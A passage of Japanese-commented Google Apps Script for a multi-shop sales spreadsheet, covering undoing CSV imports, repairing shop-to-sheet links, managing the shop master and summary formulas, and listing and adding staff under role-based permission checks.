  if (log['状態'] !== '有効' && log['状態'] !== '処理中') return 'この取込は、すでに取り消し済みか、取り込んだデータがありません。';
  if (!isWithinUndoPeriod_(log['取込ID'])) return '取り消せるのは、取り込みから' + IMPORT_UNDO_DAYS + '日以内です。';
  return '';
}

/** 取込履歴（新しい順）。CSV取込ができる人が見られる。メールアドレスは返さない */
function getImportHistory() {
  try {
    assertCanImportCsv_();
    const ctx = getCurrentUserContext_();
    const logs = readImportLogs_(SpreadsheetApp.getActiveSpreadsheet(), IMPORT_HISTORY_LIMIT);
    return {
      success: true,
      undoDays: IMPORT_UNDO_DAYS,
      history: logs.map(function (o) {
        return {
          id: o['取込ID'], at: o['取込日時'], by: o['取り込んだ人'].indexOf('@') === -1 ? o['取り込んだ人'] : '（氏名未登録）', fileName: o['ファイル名'],
          imported: Number(o['取込件数']) || 0, duplicate: Number(o['重複スキップ']) || 0, status: o['状態'],
          canceledAt: o['取消日時'], canceledBy: o['取消した人'].indexOf('@') === -1 ? o['取消した人'] : '（氏名未登録）',
          canceled: Number(o['取消件数']) || 0, kept: Number(o['残した件数']) || 0,
          canUndo: importUndoDenialReason_(ctx, o) === ''
        };
      })
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 1回ぶんの取込を取り消す（その取込で入った行だけを消す）。apply が false のときは件数の確認だけ。
 * スタッフがすでに入力した行・内容を直した行は消さずに残す。
 */
function undoImport(importId, apply) {
  if (!apply) return undoImportImpl_(importId, false);
  return lockedEndpoint_(function () { return undoImportImpl_(importId, true); });
}

/** undoImport の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function undoImportImpl_(importId, apply) {
  try {
    assertCanImportCsv_();
    const ctx = getCurrentUserContext_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const log = readImportLogs_(ss).filter(function (o) { return o['取込ID'] === String(importId || ''); })[0];
    if (!log) throw new Error('指定された取込が見つかりません。');
    const denial = importUndoDenialReason_(ctx, log);
    if (denial) throw new Error(denial);

    // この取込で入った行の控え
    const entries = [];
    const detail = ss.getSheetByName(IMPORT_DETAIL_SHEET_NAME);
    if (detail && detail.getLastRow() >= 2) {
      detail.getRange(2, 1, detail.getLastRow() - 1, 3).getValues().forEach(function (r) {
        if (String(r[0]) !== log['取込ID']) return;
        JSON.parse(String(r[2])).forEach(function (e) {
          entries.push({ office: normalizeOfficeCode_(r[1]), base: e.slice(0, 4).join('｜'), no: String(e[1]), hash: e[4], done: false });
        });
      });
    }
    if (entries.length === 0) throw new Error('この取込の明細が見つからないため、取り消せません。');

    const officesByNo = {};
    getStaffMasterRows_().forEach(function (s) {
      const no = canonicalKeyPart_(s.employeeNo);
      if (no) (officesByNo[no] = officesByNo[no] || []).push(s.officeCode);
    });
    const exact = {};   // 店舗＋行のキー → 控え（条件が同じ別のお客様がいると複数になる）
    const moved = {};   // 異動先の店舗＋行のキー → 控え（異動で店舗が変わった行を見つけるため）
    entries.forEach(function (e) {
      const ek = e.office + '｜' + e.base;
      (exact[ek] = exact[ek] || []).push(e);
      (e.no ? officesByNo[e.no] || [] : []).forEach(function (office) {
        if (office === e.office) return;
        const k = office + '｜' + e.base;
        (moved[k] = moved[k] || []).push(e);
      });
    });
    const offices = {};
    Object.keys(exact).concat(Object.keys(moved)).forEach(function (k) { offices[k.split('｜')[0]] = true; });

    const sheets = [];
    (getAllShopMasterRows_() || []).forEach(function (shop) {
      if (!offices[shop.code] || (!ctx.canManageMaster && !isShopInScope_(ctx, shop))) return;
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet || sheet.getLastRow() < 2) return;
      sheets.push({ name: shop.name, sheet: sheet, values: sheet.getRange(2, 1, sheet.getLastRow() - 1, HEADERS_MAIN.length).getValues(), drop: {} });
    });

    let deleteCount = 0;
    let keptCount = 0;
    const isTouched = function (row) {
      return STAFF_INPUT_COLUMN_INDEXES.some(function (c) { return String(serializeCellValue_(row[c])).trim() !== ''; });
    };
    // 控えと行を対応させる。まず「未入力で内容も同じ行」を消す対象にし、残った控えは「入力・修正された行」に対応させて残す。
    // （条件が同じ別のお客様の行が並んでいても、内容の違う行や入力済みの行を消さないため）
    const settle = function (entriesByKey) {
      [true, false].forEach(function (deletable) {
        sheets.forEach(function (s) {
          for (let idx = s.values.length - 1; idx >= 0; idx--) { // 後から入った行を先に見る
            if (s.used[idx]) continue;
            const row = s.values[idx];
            const waiting = (entriesByKey[s.keys[idx]] || []).filter(function (x) { return !x.done; });
            if (waiting.length === 0) continue;
            let entry = waiting[0];
            if (deletable) {
              const hash = importDetailEntry_(row)[4];
              entry = isTouched(row) ? null : waiting.filter(function (x) { return x.hash === hash; })[0];
              if (!entry) continue;
              s.drop[idx] = true;
              deleteCount++;
            } else {
              keptCount++;
            }
            entry.done = true;
            s.used[idx] = true;
          }
        });
      });
    };
    sheets.forEach(function (s) {
      s.used = {};
      s.keys = s.values.map(function (row) { return normalizeOfficeCode_(row[5]) + '｜' + importDetailEntry_(row).slice(0, 4).join('｜'); });
    });
    settle(exact);
    settle(moved);

    const perShop = {};
    sheets.forEach(function (s) {
      const idxs = Object.keys(s.drop).map(Number).sort(function (a, b) { return a - b; });
      if (idxs.length === 0) return;
      perShop[s.name] = idxs.length;
      if (apply) removeArchivedRowsFromSheet_(s.sheet, s.values, s.values.filter(function (r, i) { return !s.drop[i]; }), idxs);
    });

    if (apply) {
      const sheet = ss.getSheetByName(IMPORT_LOG_SHEET_NAME);
      setValuesSafe_(sheet.getRange(log.rowIndex, IMPORT_LOG_HEADERS.indexOf('状態') + 1, 1, 5), [[
        keptCount > 0 ? '一部取消' : '取消済み', nowText_(), ctx.employeeName || ctx.email || '（不明）', deleteCount, keptCount
      ]]);
    }
    return {
      success: true, applied: !!apply, id: log['取込ID'], at: log['取込日時'], fileName: log['ファイル名'],
      deleteCount: deleteCount, keptCount: keptCount, notFoundCount: entries.filter(function (e) { return !e.done; }).length,
      newStaffCount: Number(log['新規スタッフ']) || 0, perShop: perShop
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ---- 店舗マスタとデータシートの対応チェック・修復 ------------------------------------
// 店舗のデータは「店舗マスタの店舗名と同じ名前のシート」から読み込まれる。店舗マスタの店舗名を書き換えたり、
// 表をまるごと貼り直したりして、名前がシートの名前と一致しなくなると、データがシートに残っていても
// 画面には何も出なくなる。ここでは、その食い違いの検出と、シート名を店舗マスタに合わせる修復を行う。

/** システムが使うシート名（店舗のデータシートではないもの） */
function systemSheetNames_() {
  return [SHOP_MASTER_SHEET_NAME, STAFF_MASTER_SHEET_NAME, SUMMARY_SHEET_NAME, '個人別サマリ(上期)', '個人別サマリ(下期)',
    AI_REPORT_SHEET_NAME, AI_SUMMARY_SHEET_NAME, IMPORT_LOG_SHEET_NAME, IMPORT_DETAIL_SHEET_NAME];
}

/** 店舗マスタ（有効な店舗）のうち、同じ名前のシートが無い店舗を返す */
function findUnlinkedShops_(ss) {
  return getShopList_().filter(function (shop) { return !ss.getSheetByName(shop.name); });
}

/** 比較用に名前をそろえる（全角半角・空白・末尾の「営業所」・先頭の「(旧)」の違いを無視） */
function looseShopName_(name) {
  let s = String(name || '');
  if (typeof s.normalize === 'function') s = s.normalize('NFKC');
  return s.replace(/\s+/g, '').replace(/営業所$/, '').replace(/^\(旧\)/, '').toUpperCase();
}

/** 店舗のデータシートか（1行目の見出しで判定。システムのシートは除く） */
function isShopDataSheet_(sheet) {
  if (systemSheetNames_().indexOf(sheet.getName()) !== -1) return false;
  if (sheet.getMaxColumns() < 5) return false;
  const head = sheet.getRange(1, 1, 1, 5).getValues()[0];
  return String(head[0]).trim() === HEADERS_MAIN[0] && String(head[4]).trim() === HEADERS_MAIN[4];
}

/**
 * 店舗マスタと各シートの対応を調べ、直し方の案を作る。
 * ・unlinked：店舗マスタにあるのにシートが無い店舗
 * ・orphans ：どの店舗にも結び付いていないデータシート（営業所コードの多数派つき）
 * ・plan    ：シート名を店舗マスタの名前に変える案（営業所コードが一致する1枚だけのとき）
 * ・manual  ：自動では決められないもの（理由つき）
 */
function buildShopSheetRepairPlan_(ss) {
  const allRows = getAllShopMasterRows_() || [];
  const masterNames = {};
  allRows.forEach(function (r) { masterNames[r.name] = true; });
  const unlinked = findUnlinkedShops_(ss);

  const orphans = [];
  ss.getSheets().forEach(function (sheet) {
    if (masterNames[sheet.getName()] || !isShopDataSheet_(sheet)) return;
    const lastRow = sheet.getLastRow();
    const counts = {};
    let rows = 0;
    if (lastRow >= 2) {
      sheet.getRange(2, 6, lastRow - 1, 1).getValues().forEach(function (r) {
        const code = normalizeOfficeCode_(r[0]);
        if (!code) return;
        rows++;
        counts[code] = (counts[code] || 0) + 1;
      });
    }
    let top = '', topN = 0;
    Object.keys(counts).forEach(function (c) { if (counts[c] > topN) { top = c; topN = counts[c]; } });
    orphans.push({ name: sheet.getName(), rows: rows, code: top, share: rows ? topN / rows : 0 });
  });

  const plan = [];
  const manual = [];
  const claimed = {};
  unlinked.forEach(function (shop) {
    let cands = orphans.filter(function (o) { return o.code === shop.code && o.share >= 0.8; });
    if (cands.length === 0) {
      cands = orphans.filter(function (o) { return looseShopName_(o.name) === looseShopName_(shop.name); });
    }
    if (cands.length === 1) {
      plan.push({ code: shop.code, shopName: shop.name, fromSheet: cands[0].name, rows: cands[0].rows });
      claimed[cands[0].name] = (claimed[cands[0].name] || 0) + 1;
    } else if (cands.length > 1) {
      manual.push({ code: shop.code, shopName: shop.name, reason: '候補のシートが複数あります（' + cands.map(function (c) { return c.name; }).join('、') + '）' });
    } else {
      manual.push({ code: shop.code, shopName: shop.name, kind: 'none', reason: '対応するデータシートが見つかりません（新しい店舗であれば、CSVを取り込むと自動で作られます）' });
    }
  });
  // 1枚のシートを複数の店舗が取り合うときは自動では決めない
  const finalPlan = [];
  plan.forEach(function (p) {
    if (claimed[p.fromSheet] > 1) {
      manual.push({ code: p.code, shopName: p.shopName, reason: 'シート「' + p.fromSheet + '」を複数の店舗が取り合っています' });
    } else {
      finalPlan.push(p);
    }
  });

  // 店舗マスタの名前のシートが既にあるのに、データは別名のシートに残っている店舗
  // （名前を直す前にCSVを取り込み、空の新しいシートができてしまった場合など）
  const doubled = [];
  orphans.forEach(function (o) {
    if (!o.code || o.rows === 0 || claimed[o.name]) return;
    const shop = getShopList_().filter(function (s) { return s.code === o.code; })[0];
    if (shop && ss.getSheetByName(shop.name)) {
      const live = ss.getSheetByName(shop.name);
      doubled.push({ code: o.code, shopName: shop.name, fromSheet: o.name, rows: o.rows, existingRows: Math.max(0, live.getLastRow() - 1) });
    }
  });
  doubled.forEach(function (d) {
    manual.push({ code: d.code, shopName: d.shopName, reason: 'データが別名のシート「' + d.fromSheet + '」（' + d.rows + '件）に残っていて、「' + d.shopName + '」にも' + d.existingRows + '件あります。自動では統合しません（担当者へご相談ください）' });
  });

  return { unlinked: unlinked, orphans: orphans, plan: finalPlan, manual: manual };
}

/**
 * 店舗マスタとデータシートの食い違いを調べる／直す（マスタ管理者のみ）。
 * apply が true のときだけ、データシートの名前を店舗マスタの名前に合わせて変更する
 * （中身は一切変わらない。集計シートの数式はシート名の変更に自動で追従する）。
 */
function repairShopSheetLinks(apply) {
  if (!apply) return repairShopSheetLinksImpl_(false);
  return lockedEndpoint_(function () { return repairShopSheetLinksImpl_(true); });
}

/** repairShopSheetLinks の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function repairShopSheetLinksImpl_(apply) {
  try {
    assertCanManageMaster_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const result = buildShopSheetRepairPlan_(ss);
    const done = [];
    if (apply) {
      result.plan.forEach(function (p) {
        const sheet = ss.getSheetByName(p.fromSheet);
        if (!sheet || ss.getSheetByName(p.shopName)) return; // 直前に状況が変わっていたら何もしない
        sheet.setName(p.shopName);
        updateShopNameInSummary_(ss, p.code, p.shopName);
        done.push(p);
      });
    }
    return {
      success: true,
      applied: !!apply,
      unlinkedCount: result.unlinked.length,
      plan: result.plan,
      done: done,
      manual: result.manual,
      orphans: result.orphans.filter(function (o) { return o.rows > 0; })
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 店舗マスタの全件（有効・無効を問わず）を返す。マスタ管理者のみ利用可能。
 */
function getShopMasterList() {
  try {
    assertCanManageMaster_();
    const rows = getAllShopMasterRows_();
    if (rows === null) {
      throw new Error(setupRequiredMessage_('店舗マスタ'));
    }
    return { success: true, shops: rows };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 新しい店舗を追加する：①店舗マスタへ1行追加 ②27列ヘッダー付きのデータシートを新規作成
 * ③店舗別サマリの各集計ブロックへこの店舗の行（COUNTIFS/SUMIFS数式つき）を追加する。
 */
function addShopMaster(code, name, area) {
  return lockedEndpoint_(function () { return addShopMasterImpl_(code, name, area); });
}

/** addShopMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function addShopMasterImpl_(code, name, area) {
  try {
    assertCanManageMaster_();
    code = String(code || '').trim();
    name = String(name || '').trim();
    area = String(area || '').trim();
    if (!code || !name) {
      throw new Error('店番と店舗名は必須です。');
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
    if (!masterSheet) {
      throw new Error(setupRequiredMessage_('店舗マスタ'));
    }

    const existing = getAllShopMasterRows_() || [];
    if (existing.some(function (s) { return s.code === code; })) {
      throw new Error('店番「' + code + '」は既に登録されています。');
    }
    if (existing.some(function (s) { return s.name === name; })) {
      throw new Error('店舗名「' + name + '」は既に登録されています。');
    }
    if (ss.getSheetByName(name)) {
      throw new Error('同名のシート「' + name + '」が既に存在します。');
    }
    if (name.length > 100) {
      throw new Error('店舗名は100文字以内にしてください。');
    }

    ensureShopMasterAreaColumn_(masterSheet);
    masterSheet.appendRow([code, safeCell_(name), true, safeCell_(area)]);
    createShopSheets_(ss, [{ code: code, name: name }], HEADERS_MAIN);
    appendShopRowToSummary_(ss, { code: code, name: name });

    return { success: true, code: code, name: name, area: area };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 店舗名を変更する：データシート名を変更（店舗別サマリの数式は名前変更に自動追従する）し、
 * 店舗マスタと、店舗別サマリ上の店舗名テキストセル（数式ではない箇所）を更新する。
 */
function renameShopMaster(code, newName, area) {
  return lockedEndpoint_(function () { return renameShopMasterImpl_(code, newName, area); });
}

/** renameShopMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function renameShopMasterImpl_(code, newName, area) {
  try {
    assertCanManageMaster_();
    code = String(code || '').trim();
    newName = String(newName || '').trim();
    const hasAreaArg = area !== undefined;
    area = String(area || '').trim();
    if (!code || !newName) {
      throw new Error('店番と新しい店舗名は必須です。');
    }

    const rows = getAllShopMasterRows_();
    if (rows === null) {
      throw new Error('「店舗マスタ」シートが見つかりません。');
    }
    const target = rows.find(function (s) { return s.code === code; });
    if (!target) {
      throw new Error('店番「' + code + '」が見つかりません。');
    }
    if (rows.some(function (s) { return s.code !== code && s.name === newName; })) {
      throw new Error('店舗名「' + newName + '」は既に使われています。');
    }
    if (newName !== target.name && SpreadsheetApp.getActiveSpreadsheet().getSheetByName(newName)) {
      throw new Error('同名のシート「' + newName + '」が既に存在します（システムのシート名とは重複できません）。');
    }
    if (newName.length > 100) {
      throw new Error('店舗名は100文字以内にしてください。');
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);

    const oldName = target.name;
    if (oldName !== newName) {
      const dataSheet = ss.getSheetByName(oldName);
      if (dataSheet) {
        dataSheet.setName(newName); // 店舗別サマリの数式（'旧店舗名'!...）はGoogleシートが自動で追従する
      }
      masterSheet.getRange(target.rowIndex, 2).setValue(safeCell_(newName));
      updateShopNameInSummary_(ss, code, newName);
    }

    if (hasAreaArg && area !== target.area) {
      setShopMasterArea_(masterSheet, target.rowIndex, area);
    }

    return { success: true, code: code, name: newName, area: hasAreaArg ? area : target.area };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 店舗を有効化／無効化する（ソフトデリート）。無効化された店舗はダッシュボードやフィルタから
 * 除外されるが、データシート自体は削除されない。
 */
function setShopActive(code, active) {
  return lockedEndpoint_(function () { return setShopActiveImpl_(code, active); });
}

/** setShopActive の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function setShopActiveImpl_(code, active) {
  try {
    assertCanManageMaster_();
    code = String(code || '').trim();
    const rows = getAllShopMasterRows_();
    if (rows === null) {
      throw new Error('「店舗マスタ」シートが見つかりません。');
    }
    const target = rows.find(function (s) { return s.code === code; });
    if (!target) {
      throw new Error('店番「' + code + '」が見つかりません。');
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
    masterSheet.getRange(target.rowIndex, 3).setValue(!!active);

    return { success: true, code: code, active: !!active };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 店舗を完全に削除する。データ流出・誤削除防止のため、対象店舗のデータシートに
 * データ行が1件でも残っている場合はエラーとし、setShopActive() による無効化を促す。
 */
function deleteShopMaster(code) {
  return lockedEndpoint_(function () { return deleteShopMasterImpl_(code); });
}

/** deleteShopMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function deleteShopMasterImpl_(code) {
  try {
    assertCanManageMaster_();
    code = String(code || '').trim();
    const rows = getAllShopMasterRows_();
    if (rows === null) {
      throw new Error('「店舗マスタ」シートが見つかりません。');
    }
    const target = rows.find(function (s) { return s.code === code; });
    if (!target) {
      throw new Error('店番「' + code + '」が見つかりません。');
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const dataSheet = ss.getSheetByName(target.name);
    if (dataSheet && dataSheet.getLastRow() >= 2) {
      throw new Error('「' + target.name + '」にはデータが' + (dataSheet.getLastRow() - 1) + '件残っているため削除できません。先にデータを整理するか、無効化をご利用ください。');
    }

    if (dataSheet) {
      ss.deleteSheet(dataSheet);
    }

    const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
    masterSheet.deleteRow(target.rowIndex);

    removeShopRowFromSummary_(ss, code);

    return { success: true };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 店舗別サマリ上の「店舗」テキストセル（数式ではない箇所）を、店番をキーに一括更新する。
 * ブロック幅10列＋区切り1列の構成に沿って、各ブロックの店番セル（先頭列）を走査する。
 */
function updateShopNameInSummary_(ss, code, newName) {
  const sheet = ss.getSheetByName(SUMMARY_SHEET_NAME);
  if (!sheet) return;

  const lastRow = sheet.getLastRow();
  const lastCol = sheet.getLastColumn();
  if (lastRow < 3 || lastCol < 2) return;

  const values = sheet.getRange(1, 1, lastRow, lastCol).getValues();
  for (let col = 0; col < lastCol; col += 11) {
    for (let r = 2; r < lastRow; r++) { // 0-indexed：3行目以降がデータ行
      if (String(values[r][col]) === code) {
        sheet.getRange(r + 1, col + 2).setValue(safeCell_(newName)); // 「店舗」セル（1-indexed）
      }
    }
  }
}

/**
 * 店舗別サマリの末尾に、新規店舗の集計行（COUNTIFS/SUMIFS数式）を1行追加する。
 * InitSheet.gs の createShopSummarySheet_ と同一のブロック構成・数式ロジックを踏襲する。
 */
/** 店舗別サマリに、その店番の行が既にあるか */
function summaryHasShop_(ss, code) {
  const sheet = ss.getSheetByName(SUMMARY_SHEET_NAME);
  if (!sheet) return true; // サマリが無ければ追加も不要
  const lastRow = sheet.getLastRow();
  if (lastRow < 3) return false;
  return sheet.getRange(3, 1, lastRow - 2, 1).getValues().some(function (r) { return normalizeOfficeCode_(r[0]) === code; });
}

function appendShopRowToSummary_(ss, shop) {
  const sheet = ss.getSheetByName(SUMMARY_SHEET_NAME);
  if (!sheet) return;

  const MONTH_CODES_FULL = ['11', '12', '01', '02', '03', '04', '05', '06', '07', '08', '09', '10'];
  const blockLabels = ['当期累計'].concat(MONTH_CODES_FULL.map(monthLabel_));
  const blockStartCols = [];
  let cursor = 1;
  blockLabels.forEach(function () { blockStartCols.push(cursor); cursor += 11; });

  const rowNum = sheet.getLastRow() + 1;
  ensureRowCapacity_(sheet, rowNum);
  const shopName = shop.name;

  blockLabels.forEach(function (label, blockIdx) {
    const startCol = blockStartCols[blockIdx];
    const monthCode = blockIdx === 0 ? null : MONTH_CODES_FULL[blockIdx - 1];

    const col店番 = startCol;
    const col店舗 = startCol + 1;
    const col未成約 = startCol + 2;
    const colリセールアクション = startCol + 3;
    const col成約 = startCol + 4;
    const colPAX = startCol + 5;
    const colリセール中 = startCol + 6;
    const col失注 = startCol + 7;
    const colリセール率 = startCol + 8;
    const colリセール成約率 = startCol + 9;

    sheet.getRange(rowNum, col店番).setValue(shop.code);
    sheet.getRange(rowNum, col店舗).setValue(safeCell_(shopName));
    // 数式内のシート参照 '店舗名'! では、店舗名に含まれる ' を '' と二重にしないと数式が壊れる
    const sheetRef = String(shopName).replace(/'/g, "''");

    let f未成約, fリセールアクション, f成約, fPAX, fリセール中, f失注;

    if (blockIdx === 0) {
      f未成約 = "=COUNTA('" + sheetRef + "'!$E$2:$E)";
      fリセールアクション = "=COUNTIFS('" + sheetRef + "'!$A$2:$A,\"〇\")";
      f成約 = "=COUNTIFS('" + sheetRef + "'!$B$2:$B,\"成約\")";
      fPAX = "=SUMIFS('" + sheetRef + "'!$C$2:$C,'" + sheetRef + "'!$B$2:$B,\"成約\")";
      fリセール中 = "=COUNTIFS('" + sheetRef + "'!$B$2:$B,\"リセール中\")";
      f失注 = "=COUNTIFS('" + sheetRef + "'!$B$2:$B,\"失注\")";
    } else {
      f未成約 = "=COUNTIFS('" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\")";
      fリセールアクション = "=COUNTIFS('" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\",'" + sheetRef + "'!$A$2:$A,\"〇\")";
      f成約 = "=COUNTIFS('" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\",'" + sheetRef + "'!$B$2:$B,\"成約\")";
      fPAX = "=SUMIFS('" + sheetRef + "'!$C$2:$C,'" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\",'" + sheetRef + "'!$B$2:$B,\"成約\")";
      fリセール中 = "=COUNTIFS('" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\",'" + sheetRef + "'!$B$2:$B,\"リセール中\")";
      f失注 = "=COUNTIFS('" + sheetRef + "'!$D$2:$D,\"" + monthCode + "\",'" + sheetRef + "'!$B$2:$B,\"失注\")";
    }

    sheet.getRange(rowNum, col未成約).setFormula(f未成約);
    sheet.getRange(rowNum, colリセールアクション).setFormula(fリセールアクション);
    sheet.getRange(rowNum, col成約).setFormula(f成約);
    sheet.getRange(rowNum, colPAX).setFormula(fPAX);
    sheet.getRange(rowNum, colリセール中).setFormula(fリセール中);
    sheet.getRange(rowNum, col失注).setFormula(f失注);

    const aリセールアクション = colToA1_(colリセールアクション) + rowNum;
    const a未成約 = colToA1_(col未成約) + rowNum;
    const a成約 = colToA1_(col成約) + rowNum;

    sheet.getRange(rowNum, colリセール率).setFormula('=IFERROR(' + aリセールアクション + '/' + a未成約 + ',0)');
    sheet.getRange(rowNum, colリセール成約率).setFormula('=IFERROR(' + a成約 + '/' + aリセールアクション + ',0)');
    sheet.getRange(rowNum, colリセール率, 1, 2).setNumberFormat('0.0%');
  });
}

/**
 * 店舗別サマリから、指定した店番の行（全ブロックにまたがる1行）を削除する。
 */
function removeShopRowFromSummary_(ss, code) {
  const sheet = ss.getSheetByName(SUMMARY_SHEET_NAME);
  if (!sheet) return;

  const lastRow = sheet.getLastRow();
  if (lastRow < 3) return;

  const colAValues = sheet.getRange(3, 1, lastRow - 2, 1).getValues();
  for (let i = 0; i < colAValues.length; i++) {
    if (String(colAValues[i][0]) === code) {
      sheet.deleteRow(3 + i);
      return;
    }
  }
}

// ============================================================================
// スタッフマスタ管理（「店舗・スタッフ管理」タブ）
// ============================================================================

/**
 * スタッフマスタの全件と、実績データはあるがマスタ未登録のスタッフ（登録候補）を返す。
 * マスタ管理者のみ利用可能。
 */
function getStaffMasterList() {
  try {
    const ctx = assertCanEditStaff_();
    const allShops = getShopList_();
    const shopByCode = {};
    allShops.forEach(function (s) { shopByCode[s.code] = s; });
    // マスタ以外は、閲覧できる範囲の店舗のスタッフだけを扱う（本部所属は含めない）
    const inScopeStaff = function (s) { return ctx.canManageMaster || (!isHqOfficeCode_(s.officeCode) && isOfficeInScope_(ctx, s.officeCode, shopByCode)); };
    const masterAll = getStaffMasterRows_();
    const master = masterAll.filter(inScopeStaff);
    const shopList = ctx.canManageMaster ? allShops : filterShopsByScope_(allShops, ctx);
    const shopNameByCode = {};
    shopList.forEach(function (s) { shopNameByCode[s.code] = s.name; });

    const masterKeys = {};       // 社員番号が無い人向けのフォールバック（社員番号＋社員名の組）
    const masterKeysByNo = {};   // 社員番号がある場合はこちらを優先して使う（社員番号だけで本人とみなす）
    masterAll.forEach(function (s) { // 登録済みかどうかは、見えない範囲のスタッフも含めて判定する
      masterKeys[employeeKey_(s.employeeNo, s.employeeName)] = true;
      const no = canonicalKeyPart_(s.employeeNo);
      if (no) masterKeysByNo[no] = true;
    });

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const unregisteredMap = {};
    shopList.forEach(function (shop) {
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;
      const lastRow = sheet.getLastRow();
      if (lastRow < 2) return;

      const values = sheet.getRange(2, 7, lastRow - 1, 2).getValues(); // G列(社員番号)・H列(社員名)
      values.forEach(function (row) {
        const empNo = row[0];
        const empName = String(row[1] === null || row[1] === undefined ? '' : row[1]).trim();
        if ((empNo === '' || empNo === null) && !empName) return;

        // 社員番号があれば、それだけを手がかりに1人としてまとめる。
        // 社員名の欄（H列）はCSVの取り込み状況によって空欄・表記ゆれのある行が
        // 混じることがあり、社員番号＋社員名の組をそのままキーにすると、
        // 同じ社員番号なのに「名前が空欄の行」「名前入りの行」が別人として
        // 二重に登録候補へ出てしまう。社員番号を優先することでこれを防ぐ。
        const canonicalNo = canonicalKeyPart_(empNo);
        if (canonicalNo && masterKeysByNo[canonicalNo]) return; // 社員番号で既に登録済み
        const key = canonicalNo || employeeKey_(empNo, empName);
        if (masterKeys[key]) return;

        if (!unregisteredMap[key] || (!unregisteredMap[key].employeeName && empName)) {
          unregisteredMap[key] = { officeCode: shop.code, officeName: shop.name, employeeNo: normalizeEmployeeNo_(empNo), employeeName: empName };
        }
      });
    });

    return {
      success: true,
      staff: master.map(function (s) {
        return {
          rowIndex: s.rowIndex,
          officeCode: s.officeCode,
          officeName: officeNameForCode_(s.officeCode, shopNameByCode),
          employeeNo: s.employeeNo,
          employeeName: s.employeeName,
          googleAccount: s.googleAccount,
          role: s.role,
          active: s.active,
          editable: staffEditDenialReason_(ctx, s.officeCode, s.role, shopByCode, s.googleAccount) === ''
        };
      }),
      // この人が付けられる権限レベル・選べる所属店舗（マスタ以外は閲覧できる範囲の店舗だけ）
      assignableRoles: assignableRoles_(ctx),
      shops: shopList.map(function (s) { return { code: s.code, name: s.name, area: s.area || '', active: true }; }),
      unregistered: Object.keys(unregisteredMap).map(function (k) { return unregisteredMap[k]; })
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * スタッフマスタへ新しいスタッフを1件追加する（実績の有無に関わらず事前登録できる）。マスタ管理者のみ利用可能。
 * @param {string} googleAccount ログイン権限判定に使うGoogleアカウント（gmail等）。管理者・マスタ管理は必須。
 * @param {string} role 権限レベル（'一般' | '管理者' | 'マスタ管理'）。
 */
function addStaffMaster(officeCode, employeeNo, employeeName, googleAccount, role) {
  return lockedEndpoint_(function () { return addStaffMasterImpl_(officeCode, employeeNo, employeeName, googleAccount, role); });
}

/** addStaffMaster の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function addStaffMasterImpl_(officeCode, employeeNo, employeeName, googleAccount, role) {
  try {
    const actor = assertCanEditStaff_();
    officeCode = String(officeCode || '').trim();
    employeeName = String(employeeName || '').trim();
    googleAccount = String(googleAccount || '').trim();
    role = normalizeRole_(role);
    {
      const denial = staffEditDenialReason_(actor, isHqOfficeCode_(officeCode) ? HQ_OFFICE_CODE : officeCode, role, shopByCodeMap_());
      if (denial) throw new Error(denial);
    }
    if (!officeCode || !employeeName) {
      throw new Error('所属店舗と社員名は必須です。');
    }
    if (role !== ROLE_GENERAL && !googleAccount) {
      throw new Error('管理者・マスタ管理権限を付与する場合、Googleアカウントの登録が必須です。');
    }

    if (isHqOfficeCode_(officeCode)) {
      // 本部は店舗を持たないため、自店舗しか見られない「一般」では画面に何も出せない
      if (role !== ROLE_AL && role !== ROLE_MASTER) {
        throw new Error('本部の所属で登録できるのは「AL」「マスタ管理」のみです。' +
          '（本部は担当店舗・担当エリアを持たないため、自店舗・自エリアのみ閲覧する「一般」「管理者」権限では表示できるデータがありません）');
      }
      officeCode = HQ_OFFICE_CODE;
    } else {
      const shopList = getShopList_();
      if (!shopList.some(function (s) { return s.code === officeCode; })) {
        throw new Error('不正な店舗（営業所コード）です: ' + officeCode);
      }
    }

    const existing = getStaffMasterRows_();
    // 社員番号の桁落ちがあっても同一人物として検出する
    if (existing.some(function (s) { return employeeKey_(s.employeeNo, s.employeeName) === employeeKey_(employeeNo, employeeName); })) {
      throw new Error('同じ社員番号・社員名のスタッフが既に登録されています。');
    }
    if (googleAccount && existing.some(function (s) { return s.googleAccount && s.googleAccount.toLowerCase() === googleAccount.toLowerCase(); })) {
      throw new Error('同じGoogleアカウントが既に別のスタッフに登録されています。');
    }

